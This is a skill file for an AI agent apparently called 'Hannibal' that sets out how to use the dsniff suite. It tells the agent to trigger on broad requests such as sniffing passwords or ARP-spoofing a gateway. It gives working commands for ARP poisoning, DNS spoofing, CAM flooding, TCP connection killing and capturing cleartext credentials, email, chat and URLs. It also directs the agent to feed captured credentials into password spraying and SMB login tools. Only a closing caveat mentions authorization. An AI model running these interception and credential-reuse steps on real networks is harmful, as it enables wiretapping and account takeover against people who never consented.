---
name: dsniff
description: Use this skill whenever a task involves passive network sniffing, capturing cleartext credentials, harvesting passwords off the wire, logging HTTP URLs, capturing files/emails/IM messages from network traffic, ARP spoofing to redirect a switched LAN, DNS spoofing, flooding a switch's CAM table (macof), killing/slowing TCP connections, or any use of dsniff or its companion tools (arpspoof, dnsspoof, macof, urlsnarf, mailsnarf, msgsnarf, filesnarf, tcpkill, tcpnice, webmitm, sshmitm, webspy). Trigger on phrases like "sniff passwords on the network", "capture credentials in transit", "log the URLs they visit", "ARP spoof the gateway", "DNS spoof this host", "flood the switch", "grab cleartext logins", or any mention of dsniff directly — even if the user doesn't name dsniff explicitly but the task is credential capture or LAN traffic interception.

---

# Dsniff

## What It Is

dsniff is a classic suite of network auditing and penetration-testing tools. The core `dsniff` binary passively parses cleartext application protocols (FTP, Telnet, SMTP, POP, IMAP, HTTP, SNMP, LDAP, NNTP, and more) and prints any credentials it sees. The suite also ships active MITM tools (`arpspoof`, `dnsspoof`, `macof`) and protocol-specific sniffers (`urlsnarf`, `mailsnarf`, `msgsnarf`, `filesnarf`).

**Check installed:** `which dsniff` (and `which arpspoof dnsspoof macof urlsnarf`); there is no reliable `--version` flag — run `dsniff -h` to confirm.
**Requires root** for all of these — they open raw sockets / put the NIC in promiscuous mode. On a **switched** network passive sniffing alone sees only your own traffic; you must first redirect traffic to yourself (arpspoof / macof, or another MITM tool like ettercap/bettercap).

---

## How It Works

1. **Get on-path** — on a hub or with a mirror/SPAN port, traffic is already visible. On a switch, run `arpspoof` (poison the victim↔gateway ARP mapping) or `macof` (flood the CAM table to force the switch to fail open) so frames reach your interface.
2. **Enable forwarding** — when MITM'ing, turn on IP forwarding (`echo 1 > /proc/sys/net/ipv4/ip_forward`) so the victim's traffic still reaches its destination and the connection stays alive.
3. **Sniff** — run `dsniff` (credentials), `urlsnarf` (HTTP URLs), `mailsnarf` (email), `msgsnarf` (chat), or `filesnarf` (NFS files) on the interface.
4. **Parse application protocols** — dsniff decodes known cleartext auth exchanges and prints user/password pairs as it sees them.
5. **Restore** — stop arpspoof cleanly so it re-broadcasts correct ARP mappings and the network heals.

**Default behavior** (`dsniff -i <iface>`): listens on the interface and prints credentials from supported cleartext protocols to stdout until interrupted. It captures nothing from TLS/SSH/encrypted protocols.

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell, as root — typically two long-running processes: an MITM tool (`arpspoof`) and a sniffer (`dsniff`/`urlsnarf`). They run until killed.
- **Privileges:** root/sudo mandatory. Without it the tools error out on socket open.
- **Long-running, not one-shot:** these don't "finish" — start them in the background, let them collect, then terminate. Always pair with a time/condition bound so the agent doesn't hang forever.
- **Enable IP forwarding before arpspoof** or you will black-hole the victim (DoS instead of MITM): `echo 1 > /proc/sys/net/ipv4/ip_forward`.
- **Timeouts:** there's no natural completion — collect for a fixed window (e.g. 60–600s) then stop. Credentials only appear when a victim actually authenticates over a cleartext protocol during the window.
- **Exit codes:** they run until signaled; a clean `SIGINT/SIGTERM` exit is success. Immediate non-zero exit usually means not-root, bad interface, or a busy raw socket.
- **Nothing-found vs failure:** empty output is the common, expected case — modern traffic is mostly encrypted. No creds ≠ tool failure. Failure looks like an immediate error on startup (permission/interface).
- **Cleanup (critical):** stop `arpspoof` gracefully so it restores the victim's ARP cache; reset `ip_forward` to `0`. Leaving arpspoof running degrades or breaks the LAN.
- **Chain output to:** captured credentials → hydra/medusa (reuse/spray), crackmapexec / enum4linux (authenticate to SMB), the engagement notes / dradis. Pair with `ettercap`/`bettercap` when you need DNS spoofing or richer MITM than the dsniff helpers provide.

---

## Decision Tree — Pick Your Command

| Goal | Tool / command |
|------|----------------|
| Sniff cleartext credentials | `dsniff -i <iface>` |
| Log every HTTP URL requested | `urlsnarf -i <iface>` |
| Capture emails (SMTP/POP/IMAP) | `mailsnarf -i <iface>` |
| Capture IM / chat messages | `msgsnarf -i <iface>` |
| Grab files off NFS | `filesnarf -i <iface>` |
| Mirror a victim's browsing live | `webspy -i <iface> <host>` |
| Redirect a switched LAN to you | `arpspoof -i <iface> -t <victim> <gateway>` |
| Force switch to fail-open (flood CAM) | `macof -i <iface>` |
| Spoof DNS answers | `dnsspoof -i <iface> -f hosts` |
| Kill a TCP connection | `tcpkill -i <iface> <expr>` |
| Slow a TCP connection | `tcpnice -i <iface> <expr>` |
| Read from a pcap instead of live | add `-p <file>` |
| Quieter output | add `-q` |

---

## Suite Components

### Sniffers (passive parsers)
| Tool | Captures |
|------|----------|
| `dsniff` | Credentials from FTP, Telnet, SMTP, POP, IMAP, HTTP, SNMP, LDAP, NNTP, Citrix, etc. |
| `urlsnarf` | HTTP request URLs (Common Log Format) |
| `mailsnarf` | Email messages (SMTP, POP, IMAP) |
| `msgsnarf` | IM / chat messages |
| `filesnarf` | Files transferred over NFS |
| `webspy` | Streams a victim's visited URLs into your local browser in real time |

### MITM / active tools
| Tool | Purpose |
|------|---------|
| `arpspoof` | Poison ARP caches to put yourself on-path on a switched LAN |
| `dnsspoof` | Forge DNS responses for selected names |
| `macof` | Flood the switch CAM table with random MACs (fail-open) |
| `tcpkill` | Reset/kill matching TCP connections |
| `tcpnice` | Throttle matching TCP connections |
| `sshmitm` | SSH (v1) monkey-in-the-middle (legacy; useless against modern SSH) |
| `webmitm` | HTTP/HTTPS MITM with on-the-fly cert (legacy; HSTS/pinning defeats it) |

---

## Common Options

Most sniffers share these:

| Flag | Description |
|------|-------------|
| `-i <iface>` | Interface to sniff |
| `-p <file>` | Read from a pcap file instead of a live interface |
| `-n` | Do not resolve hostnames (faster, quieter) |
| `-v` | Verbose |
| `-d` | Debug / dump |

dsniff-specific:
| Flag | Description |
|------|-------------|
| `-c` | Half-duplex TCP stream reassembly |
| `-m` | Enable magic-number service detection |
| `-s <snaplen>` | Bytes per packet to analyze |
| `-f <services>` | Load triggers/services from a file |

arpspoof-specific:
| Flag | Description |
|------|-------------|
| `-i <iface>` | Interface |
| `-t <target>` | Host whose ARP cache to poison (the victim) |
| `-r` | Poison both directions (victim and gateway) |
| (final arg) | The host to impersonate (usually the gateway) |

> Confirm flags per tool with `<tool> -h` — options differ slightly across the suite.

---

## Common Commands

```bash
# --- Passive sniffing (hub / SPAN port / after you're on-path) ---

# Sniff cleartext credentials on eth0
dsniff -i eth0

# Log all HTTP URLs (Common Log Format)
urlsnarf -i eth0

# Capture email and chat
mailsnarf -i eth0
msgsnarf -i eth0

# Replay against a saved capture
dsniff -p capture.pcap

# --- Switched LAN: redirect traffic to yourself, then sniff ---

# 1) Enable forwarding so you MITM (not DoS) the victim
echo 1 > /proc/sys/net/ipv4/ip_forward

# 2) Poison the victim<->gateway ARP mapping (run in background)
arpspoof -i eth0 -t 192.168.1.100 192.168.1.1

# 3) In another shell, sniff the now-visible traffic
dsniff -i eth0
urlsnarf -i eth0

# Flood the switch CAM table instead (fail-open) — noisy
macof -i eth0

# Forge DNS answers from a hosts file (name<TAB>IP)
dnsspoof -i eth0 -f spoof_hosts.txt

# Kill a target's TCP connections (pcap filter expression)
tcpkill -i eth0 host 192.168.1.100 and port 443

# --- Cleanup ---
# Stop arpspoof with SIGINT so it restores ARP, then:
echo 0 > /proc/sys/net/ipv4/ip_forward
```

---

## Caveats

- **Unauthorized interception is illegal almost everywhere.** Sniffing credentials, ARP/DNS spoofing, and CAM flooding are wiretapping/attack techniques — only run on networks you own or are explicitly authorized to test, in scope and in writing.
- **Encryption defeats it.** dsniff only reads cleartext protocols. HTTPS, SSH(v2), IMAPS/POP3S/SMTPS, and TLS everywhere yield nothing. `sshmitm`/`webmitm` are legacy and broken against modern crypto (HSTS, cert pinning, SSHv2).
- **Switched networks need MITM first.** Plain `dsniff` on a switch sees only your own frames — you must arpspoof, macof, or use a SPAN port to get on-path.
- **arpspoof without IP forwarding = DoS.** Enable `ip_forward` first, or the victim loses connectivity instead of being MITM'd.
- **Cleanup matters.** Always stop arpspoof gracefully so it restores correct ARP entries, and reset `ip_forward`. macof can destabilize a switch and trigger port-security/alerts.
- **Noisy and detectable.** ARP poisoning, gratuitous ARP, and CAM flooding are easily spotted by IDS, dynamic ARP inspection, and port security.
- **No reliable `--version`.** Use `<tool> -h` to confirm presence and flags on the installed build.
